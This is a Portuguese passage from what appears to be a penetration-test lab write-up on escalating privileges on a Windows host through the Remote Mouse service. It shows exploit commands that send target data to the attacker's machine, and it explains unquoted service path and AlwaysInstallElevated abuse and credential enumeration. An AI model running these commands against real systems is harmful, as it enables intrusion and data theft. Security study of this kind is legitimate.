Como o alvo já tem o Remote Mouse instalado (é o serviço que estamos explorando), e o PoC público mostra que `RemoteMouseService` roda como `LocalSystem` com o binário em `C:\Program Files (x86)\Remote Mouse\RemoteMouseService.exe` — um caminho com espaços — vale confirmar se está sem aspas na configuração real deste alvo:

```bash
python3 pwn_shell.py 192.168.139.199 "powershell -c \"(Get-WmiObject Win32_Service -Filter \\\"Name='RemoteMouseService'\\\").PathName | Invoke-RestMethod -Uri http://192.168.45.205:9090 -Method POST\""
```

**Hipótese a confirmar:** se o `PathName` retornado **não** estiver entre aspas duplas, o Windows tenta interpretar cada espaço como possível fim do caminho do executável, testando nesta ordem:
- `C:\Program.exe`
- `C:\Program Files.exe`
- `C:\Program Files (x86)\Remote.exe`
- `C:\Program Files (x86)\Remote Mouse\RemoteMouseService.exe` (o real, testado por último)

Se qualquer uma das pastas intermediárias (`C:\`, `C:\Program Files (x86)\`) for gravável pelo usuário atual (`divine`), dá para colocar um executável malicioso em um desses caminhos e ele roda como `LocalSystem` no próximo start do serviço (reboot, ou `sc stop`/`sc start` se tivermos permissão). Verificar permissão de escrita:

```bash
python3 pwn_shell.py 192.168.139.199 "icaks C:\ /T | Invoke-RestMethod -Uri http://192.168.45.205:9090 -Method POST"
```

(nota: comando `icacls`, não `icaks` — corrigir o typo antes de executar de verdade).

### 3. Checklist padrão de enumeração de privilégios Windows

Rodar em sequência (cada um como um comando separado via `pwn_shell.py`, exfiltrando via `Invoke-RestMethod` para a porta 9090, igual ao padrão acima):

| Comando | O que revela |
|---|---|
| `whoami /priv` | Privilégios do token atual — principalmente `SeImpersonatePrivilege` (abre caminho para PrintSpoofer/GodPotato) |
| `whoami /groups` | Se o usuário está em algum grupo privilegiado |
| `systeminfo` | Build exata do Windows, hotfixes instalados — para cruzar com exploits de kernel conhecidos |
| `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` e o mesmo em `HKCU` | Se ambas existirem e forem `1`, qualquer `.msi` malicioso instala como SYSTEM |
| `schtasks /query /fo LIST /v` | Tarefas agendadas rodando como outro usuário/SYSTEM que possam ter script gravável |
| `cmdkey /list` | Credenciais salvas no Windows Credential Manager |

### 4. Candidato de GUI (CVE-2021-35448) — provavelmente inviável sem RDP

O exploit **EDB-50047** (`CVE-2021-35448`) abre um `cmd.exe` como Administrador através do menu "Settings → Change... → Image Transfer Folder" do próprio app Remote Mouse, digitando `C:\Windows\System32\cmd.exe` na caixa "Salvar como" do Windows. **Esse ataque exige ver e clicar na interface gráfica do app** (não dá para fazer só com injeção de teclado às cegas, porque é preciso navegar visualmente até o botão certo). Só vale a pena tentar se, em algum momento, houver acesso RDP (porta 3389, já confirmada aberta) — o que exigiria credenciais válidas primeiro.

### Ordem de prioridade sugerida

1. Confirmar caminho do WinPEAS e capturar sua saída completa (passo 1) — é o mais barato e cobre praticamente todo o checklist manual de uma vez.
2. Ler o resultado do WinPEAS antes de decidir entre os passos 2, 3 ou 4 — ele costuma já apontar o vetor certo (serviço mal configurado, privilégio de token, senha em arquivo, etc.), evitando testar tudo manualmente às cegas.

---

## Glossário

| Termo | Significado |
|---|---|
| **RCE (Remote Code Execution)** | Execução de código/comando arbitrário no alvo, disparada remotamente pela rede |
| **LPE (Local Privilege Escalation)** | Técnica para elevar privilégios já tendo acesso local (não-admin → admin/SYSTEM) |
| **Handshake** | Troca inicial de bytes fixos entre cliente e servidor para "se identificarem" antes da comunicação real — usada aqui só como *fingerprint* do serviço |
| **Keystroke injection** | Técnica de simular pressionamentos de tecla remotamente, como se fosse um teclado físico conectado |
| **Exfiltração via path de URL** | Técnica de vazar dados fazendo o alvo requisitar uma URL cujo caminho contém o dado sensível, aproveitando que servidores web logam a URL completa antes de processar a resposta |
| **Stager** | Pequeno programa inicial que só existe para baixar e executar o payload real (usado por muitos módulos Metasploit) |
| **Unquoted Service Path** | Falha de configuração onde o caminho do executável de um serviço do Windows tem espaços mas não está entre aspas, permitindo que o Windows tente executar um binário forjado num caminho intermediário |
| **`LocalSystem`** | Conta de serviço do Windows com privilégios equivalentes a SYSTEM — o nível mais alto de privilégio local |
| **`SeImpersonatePrivilege`** | Privilégio de token do Windows que, se presente, geralmente permite escalar para SYSTEM via ferramentas tipo PrintSpoofer/GodPotato |
| **WinPEAS** | Script/binário de enumeração automática de privilégios Windows, parte do projeto PEASS-ng |
| **`AlwaysInstallElevated`** | Configuração de registro que, se ativada nos dois hives (`HKLM` e `HKCU`), faz qualquer `.msi` instalar com privilégios de SYSTEM |

---

## Checklist final — o que um humano deveria SEMPRE observar

1. **Confirmar de qual IP realmente veio uma linha de log** antes de interpretar — neste engajamento, duas vezes uma requisição do próprio Kali (`192.168.45.205`) quase foi confundida com uma resposta do alvo.
2. **Descobrir qual arquivo de log um processo está realmente usando** via `/proc/<pid>/fd`, em vez de assumir pelo nome do arquivo no diretório de trabalho — havia logs obsoletos (`httpserver.log`, `httpserver2.log`) que não eram o log ativo.
3. **Não confiar em inferência sem o comando de origem documentado** — os achados da Fase 8 (`GET /r/`, `GET /elev/no`) são pistas, não fatos, exatamente porque o comando que os gerou não ficou registrado em nenhum arquivo.
4. **Duas fontes de evidência independentes concordando** (handshake manual + confirmação do próprio Metasploit, na Fase 3/4) é o padrão de confiança a buscar antes de declarar algo "confirmado".
5. **Ler o resultado do WinPEAS por completo antes de escolher um vetor de privesc** — evita gastar tempo testando manualmente algo que o script já teria identificado.
